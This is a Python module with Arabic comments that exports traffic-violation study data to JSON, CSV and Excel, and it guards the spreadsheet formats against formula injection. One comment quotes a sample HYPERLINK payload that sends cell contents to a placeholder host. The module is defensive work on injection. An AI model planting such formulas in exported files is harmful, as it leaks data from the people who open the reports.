"""تصدير الدراسات بصيغ متعددة (JSON, CSV, Excel, PDF عربي)."""

from __future__ import annotations

import csv
import json
import logging
from dataclasses import asdict
from datetime import datetime
from pathlib import Path
from typing import Any

from app.constants import source_type_name, violation_type_name
from app.core.anonymizer import (
    anonymization_salt,
    anonymize_study,
    anonymize_violation_rows,
    pseudonymize_plate,
)
from app.core.dashboard import DashboardService, ViolationRow
from app.core.pdf_report import (
    _by_type_table,
    _kpi_table,
    _violations_table,
    export_pdf,
    find_arabic_font,
)

logger = logging.getLogger(__name__)


# ============================================
# تجميع دراسة كاملة
# ============================================
def build_study(service: DashboardService, *, anonymize: bool = False) -> dict[str, Any]:
    """يجمع كل بيانات الدراسة في dict واحد قابل للتسلسل.

    `anonymize=True` يُسقط ما يعرّف بالأشخاص (انظر `core/anonymizer.py`).

    المؤشرات والتجميعات لا تشمل الإيجابيات الكاذبة، بينما `violations` تضم كل
    الصفوف بعمود `review_status` حتى تبقى دقة الكواشف قابلة للقياس من الملف.
    """
    kpis = service.get_kpis()
    study = {
        "generated_at": datetime.now().isoformat(),
        "kpis": asdict(kpis),
        "violations": [asdict(v) for v in service.list_violations()],
        "by_type": service.violations_by_type(),
        "by_hour": service.violations_by_hour(),
        "by_weekday": service.violations_by_weekday(),
        "by_review_status": service.violations_by_review_status(),
    }
    return anonymize_study(study) if anonymize else study


# ============================================
# JSON
# ============================================
def export_json(study: dict[str, Any], output_path: Path | str) -> Path:
    """يكتب الدراسة كـ JSON بدعم عربي كامل."""
    out = Path(output_path)
    out.parent.mkdir(parents=True, exist_ok=True)
    out.write_text(
        json.dumps(study, ensure_ascii=False, indent=2, default=_json_default),
        encoding="utf-8",
    )
    return out


def _json_default(value: object) -> str:
    if isinstance(value, datetime):
        return value.isoformat()
    isoformat = getattr(value, "isoformat", None)
    if callable(isoformat):
        return str(isoformat())
    return str(value)


# ============================================
# تنقية خلايا الجداول (Formula Injection)
# ============================================
# Excel و Google Sheets و LibreOffice تُقيّم أي خلية تبدأ بـ`=` أو `+` أو `-`
# أو `@` كصيغة. حقول المخالفة تأتي من نص حرّ (`notes` من الحوار اليدوي)، ومن
# OCR، ومن اسم ملف يتحكم به من أرسل المقطع — فقيمة مثل
# `=HYPERLINK("http://x/?"&A1,"اضغط")` تُحوّل «تصدير دراسة» إلى قناة تسريب
# بيانات أو تنفيذ (DDE) على جهاز **من يفتح التقرير**: باحث أو جهة أخرى، لا من
# ولّد الملف. الفاصلة العليا البادئة تجعل الخلية نصاً صريحاً ولا تظهر للقارئ.
# مرجع: OWASP CSV Injection.
_FORMULA_PREFIXES: tuple[str, ...] = ("=", "+", "-", "@", "\t", "\r")


def sanitize_cell(value: Any) -> Any:
    """يُبطل تقييم الصيغ: يسبق كل نص يبدأ ببادئة خطرة بفاصلة عليا.

    غير النصوص تُمرَّر كما هي (الأرقام والتواريخ لا تُقيَّم كصيغ).
    """
    if isinstance(value, str) and value.startswith(_FORMULA_PREFIXES):
        return "'" + value
    return value


# ============================================
# CSV
# ============================================
CSV_COLUMNS: tuple[str, ...] = (
    "id",
    "video_id",
    "video_filename",
    "violation_type",
    "violation_type_ar",
    "start_ms",
    "end_ms",
    "confidence",
    "license_plate",
    "review_status",
    "notes",
)


def export_csv(violations: list[ViolationRow], output_path: Path | str) -> Path:
    """يصدّر قائمة المخالفات كـ CSV."""
    out = Path(output_path)
    out.parent.mkdir(parents=True, exist_ok=True)
    with out.open("w", encoding="utf-8-sig", newline="") as fp:
        writer = csv.DictWriter(fp, fieldnames=CSV_COLUMNS)
        writer.writeheader()
        for v in violations:
            row = {col: sanitize_cell(getattr(v, col, "")) for col in CSV_COLUMNS}
            writer.writerow(row)
    return out


# ============================================
# Excel (لو openpyxl متاح)
# ============================================
def export_excel(
    study: dict[str, Any],
    violations: list[ViolationRow],
    output_path: Path | str,
) -> Path:
    """يصدّر الدراسة كـ Excel متعدد الـ sheets."""
    try:
        from openpyxl import Workbook
    except ImportError as exc:
        raise RuntimeError("يحتاج openpyxl — ثبّت requirements.txt") from exc

    out = Path(output_path)
    out.parent.mkdir(parents=True, exist_ok=True)
    wb = Workbook()

    # Summary sheet
    summary = wb.active
    summary.title = "الملخص"
    kpis = study.get("kpis", {})
    summary.append(["مؤشر", "القيمة"])
    summary.append(["إجمالي المقاطع", kpis.get("total_videos", 0)])
    summary.append(["إجمالي المخالفات", kpis.get("total_violations", 0)])
    summary.append(["إيجابيات كاذبة مستثناة", kpis.get("excluded_false_positives", 0)])
    summary.append(["متوسط مخالفات/مقطع", round(kpis.get("avg_violations_per_video", 0.0), 2)])
    summary.append([])
    summary.append(["المصدر", "عدد المقاطع"])
    for src, count in (kpis.get("sources_breakdown") or {}).items():
        ar = source_type_name(src)
        summary.append([ar, count])

    # By type sheet
    by_type_sheet = wb.create_sheet("حسب النوع")
    by_type_sheet.append(["النوع (الكود)", "النوع (عربي)", "العدد"])
    for vtype, count in study.get("by_type", []):
        by_type_sheet.append([sanitize_cell(vtype), violation_type_name(vtype), count])

    # By hour sheet
    by_hour_sheet = wb.create_sheet("حسب الساعة")
    by_hour_sheet.append(["الساعة", "عدد المخالفات"])
    for hour, count in study.get("by_hour", []):
        by_hour_sheet.append([hour, count])

    # Details sheet — كل قيمة نصية مُنقّاة من الصيغ قبل الكتابة
    details = wb.create_sheet("التفاصيل")
    details.append(list(CSV_COLUMNS))
    for v in violations:
        details.append([sanitize_cell(getattr(v, col, "")) for col in CSV_COLUMNS])

    wb.save(out)
    return out


# ============================================
# تسجيل التصدير في DB
# ============================================
def record_export(
    db: Any,
    *,
    study_name: str,
    fmt: str,
    output_path: Path,
    filter_json: str | None = None,
) -> None:
    """يُسجّل تصديراً في جدول exports."""
    db.execute(
        "INSERT INTO exports (study_name, filter_json, format, output_path) " "VALUES (?, ?, ?, ?)",
        (study_name, filter_json, fmt, str(output_path)),
    )


__all__ = [
    "_by_type_table",
    "_kpi_table",
    "_violations_table",
    "find_arabic_font",
    "anonymization_salt",
    "sanitize_cell",
    "anonymize_study",
    "anonymize_violation_rows",
    "build_study",
    "export_csv",
    "export_excel",
    "export_json",
    "export_pdf",
    "pseudonymize_plate",
    "record_export",
]
